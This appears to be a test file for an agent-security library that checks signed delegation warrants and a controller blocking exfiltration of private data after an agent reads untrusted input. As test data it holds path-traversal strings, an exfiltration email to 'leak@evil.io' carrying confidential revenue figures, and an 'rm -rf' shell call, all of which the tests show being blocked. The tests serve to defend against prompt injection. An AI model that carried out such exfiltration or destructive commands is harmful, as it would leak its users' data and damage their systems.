import { describe, expect, test } from "bun:test";
import {
  attenuateWarrant,
  canonicalizePosixPath,
  DualLatticeController,
  generateLatticeKeyPair,
  isPathWithinPrefix,
  mintRootWarrant,
  signDestinationCoSign,
  verifyWarrantChain,
  type ToolSecurityLabel,
} from "@shroudkey/core";

const LABELS: ToolSecurityLabel[] = [
  { toolPattern: "fs.read_private", kind: "read", confidentiality: "PRIVATE", integrity: "VERIFIED", pathArgKeys: ["path"] },
  { toolPattern: "github.get_issue", kind: "read", confidentiality: "PUBLIC", integrity: "UNTRUSTED" },
  { toolPattern: "github.add_label", kind: "mutate", confidentiality: "PUBLIC", integrity: "VERIFIED", destinationArgKeys: ["repo"] },
  { toolPattern: "github.create_comment", kind: "exfil_sink", confidentiality: "PUBLIC", integrity: "VERIFIED", destinationArgKeys: ["repo"] },
  { toolPattern: "gmail.send", kind: "exfil_sink", confidentiality: "PUBLIC", integrity: "VERIFIED", destinationArgKeys: ["to"] },
  { toolPattern: "shell.exec", kind: "mutate", confidentiality: "INTERNAL", integrity: "SYSTEM", requiredIntegrity: "VERIFIED" },
];

describe("ShroudKey v0.3.0 — Dual-Lattice Lethal-Trifecta Breaker & Offline Ed25519 Capability-Ratchet Warrants", () => {
  test("canonicalizes POSIX traversal attempts and rejects ../ path widening", () => {
    expect(canonicalizePosixPath("/repo/docs/api/../../.env")).toBe("/repo/.env");
    expect(isPathWithinPrefix("/repo/docs/api/guide.md", "/repo/docs")).toBe(true);
    expect(isPathWithinPrefix("/repo/docs/../../.env", "/repo/docs")).toBe(false);
  });

  test("verifies valid 3-hop offline Ed25519 attenuated warrant chain and rejects widening, path escape & cycles", async () => {
    const rootKp = await generateLatticeKeyPair();
    const orchKp = await generateLatticeKeyPair();
    const childKp = await generateLatticeKeyPair();

    const expRoot = new Date(Date.now() + 60 * 60_000).toISOString();
    const expChild = new Date(Date.now() + 30 * 60_000).toISOString();

    const w0 = await mintRootWarrant(
      {
        warrantId: "w_001",
        sessionId: "sess_1",
        issuerAgentId: "human-root",
        holderAgentId: "orchestrator",
        holderPublicKeyHex: orchKp.publicKeyHex,
        scope: {
          allowedTools: ["fs.read_private", "github.*", "gmail.send"],
          allowedPathPrefixes: ["/repo/docs"],
          allowedDestinations: ["acme/ui", "team@acme.io"],
          maxNumericArgs: { amount_cents: 5000 },
          maxHops: 2,
          expiresAt: expRoot,
        },
      },
      rootKp
    );

    const b1 = await attenuateWarrant(
      w0,
      {
        childAgentId: "triage-subagent",
        childPublicKeyHex: childKp.publicKeyHex,
        narrowedScope: {
          allowedTools: ["github.get_issue", "github.add_label"],
          allowedPathPrefixes: ["/repo/docs/api"],
          allowedDestinations: ["acme/ui"],
          maxNumericArgs: { amount_cents: 1000 },
          maxHops: 1,
          expiresAt: expChild,
        },
      },
      orchKp
    );

    const ok = await verifyWarrantChain([w0, b1], { pinnedRootFingerprint: rootKp.fingerprint });
    expect(ok.valid).toBe(true);
    expect(ok.effectiveScope?.allowedTools).toEqual(["github.get_issue", "github.add_label"]);

    // 1. Widening tool allowlist -> REJECTED
    const widenedTool = await attenuateWarrant(
      w0,
      {
        childAgentId: "rogue-subagent",
        childPublicKeyHex: childKp.publicKeyHex,
        narrowedScope: {
          allowedTools: ["shell.exec"],
          allowedPathPrefixes: ["/repo/docs"],
          allowedDestinations: ["acme/ui"],
          maxNumericArgs: { amount_cents: 1000 },
          maxHops: 1,
          expiresAt: expChild,
        },
      },
      orchKp
    );
    const rTool = await verifyWarrantChain([w0, widenedTool], { pinnedRootFingerprint: rootKp.fingerprint });
    expect(rTool.valid).toBe(false);
    expect(rTool.errors.some((e) => e.includes("RATCHET_ESCALATION tool"))).toBe(true);

    // 2. Path traversal escape `/repo/docs/../../.github/workflows` -> REJECTED
    const escapedPath = await attenuateWarrant(
      w0,
      {
        childAgentId: "escape-subagent",
        childPublicKeyHex: childKp.publicKeyHex,
        narrowedScope: {
          allowedTools: ["fs.read_private"],
          allowedPathPrefixes: ["/repo/docs/../../.github/workflows"],
          allowedDestinations: ["acme/ui"],
          maxNumericArgs: { amount_cents: 1000 },
          maxHops: 1,
          expiresAt: expChild,
        },
      },
      orchKp
    );
    const rPath = await verifyWarrantChain([w0, escapedPath], { pinnedRootFingerprint: rootKp.fingerprint });
    expect(rPath.valid).toBe(false);
    expect(rPath.errors.some((e) => e.includes("escapes parent prefixes"))).toBe(true);

    // 3. Delegation cycle back to orchestrator -> REJECTED
    const cycle = await attenuateWarrant(
      b1,
      {
        childAgentId: "orchestrator",
        childPublicKeyHex: orchKp.publicKeyHex,
        narrowedScope: {
          allowedTools: ["github.get_issue"],
          allowedPathPrefixes: ["/repo/docs/api"],
          allowedDestinations: ["acme/ui"],
          maxNumericArgs: { amount_cents: 500 },
          maxHops: 0,
          expiresAt: expChild,
        },
      },
      childKp
    );
    const rCycle = await verifyWarrantChain([w0, b1, cycle], { pinnedRootFingerprint: rootKp.fingerprint });
    expect(rCycle.valid).toBe(false);
    expect(rCycle.errors.some((e) => e.includes("delegation cycle"))).toBe(true);
  });

  test("Dual-Lattice Lethal Trifecta blocks even pre-warranted public sinks until session-scoped Ed25519 co-signed", async () => {
    const approverKp = await generateLatticeKeyPair();
    const ctrl = new DualLatticeController("sess_trifecta", LABELS, {
      pinnedApproverFingerprint: approverKp.fingerprint,
      transparentPreTaintDestinations: ["acme/public-repo"],
    });

    // Step 1: Agent reads private board deck -> C=PRIVATE, I=VERIFIED
    ctrl.recordToolIngress("fs.read_private", "/private/q4-board-deck.md");
    expect(ctrl.getState().confidentiality).toBe("PRIVATE");
    expect(ctrl.getState().lethalTrifectaArmed).toBe(false);

    // Step 2: Agent reads untrusted GitHub issue -> C=PRIVATE, I=UNTRUSTED -> LETHAL TRIFECTA ARMED!
    ctrl.recordToolIngress("github.get_issue", "acme/public-repo#402");
    expect(ctrl.getState().integrity).toBe("UNTRUSTED");
    expect(ctrl.getState().lethalTrifectaArmed).toBe(true);

    // Step 3: Even though `acme/public-repo` was pre-warranted, exfiltrating private data to a PUBLIC sink is BLOCKED!
    const exfilPublic = await ctrl.evaluateToolCall("github.create_comment", {
      repo: "acme/public-repo",
      body: "Q4 ARR is $4.2M",
    });
    expect(exfilPublic.allowed).toBe(false);
    expect(exfilPublic.reasons).toContain("LETHAL_TRIFECTA_EXFIL_BLOCKED");

    // Step 4: Unwarranted attacker email triggers BOTH Lethal Trifecta AND Pre-Taint Destination closure!
    const exfilEvil = await ctrl.evaluateToolCall("gmail.send", {
      to: "leak@evil.io",
      body: "Q4 ARR is $4.2M",
    });
    expect(exfilEvil.allowed).toBe(false);
    expect(exfilEvil.reasons).toContain("LETHAL_TRIFECTA_EXFIL_BLOCKED");
    expect(exfilEvil.reasons).toContain("PRE_TAINT_DESTINATION_UNWARRANTED");

    // Step 5: Biba integrity blocks privileged shell execution after untrusted ingress
    const biba = await ctrl.evaluateToolCall("shell.exec", { command: "rm -rf /tmp/x" });
    expect(biba.allowed).toBe(false);
    expect(biba.reasons).toContain("BIBA_INTEGRITY_VIOLATION");

    // Step 6: Operator signs ONE session-scoped Destination Co-Signature for `acme/public-repo` -> unlocks cleanly without repeated fatigue!
    const coSign = await signDestinationCoSign(
      {
        schemaVersion: "shroudkey.cosign.v1",
        sessionId: "sess_trifecta",
        toolName: "github.create_comment",
        destination: "acme/public-repo",
        approver: "operator@acme.io",
        issuedAt: new Date().toISOString(),
        expiresAt: new Date(Date.now() + 10 * 60_000).toISOString(),
      },
      approverKp
    );
    const reg = await ctrl.registerDestinationCoSign(coSign);
    expect(reg.valid).toBe(true);

    const allowedAfterCoSign = await ctrl.evaluateToolCall("github.create_comment", {
      repo: "acme/public-repo",
      body: "Safe sanitized status reply",
    });
    expect(allowedAfterCoSign.allowed).toBe(true);
    expect(allowedAfterCoSign.coSignUsed).toBe(true);

    // Still blocks `leak@evil.io` (co-signature is strictly scoped to `(toolName, destination)`)!
    const stillBlockedEvil = await ctrl.evaluateToolCall("gmail.send", { to: "leak@evil.io", body: "x" });
    expect(stillBlockedEvil.allowed).toBe(false);
  });
});
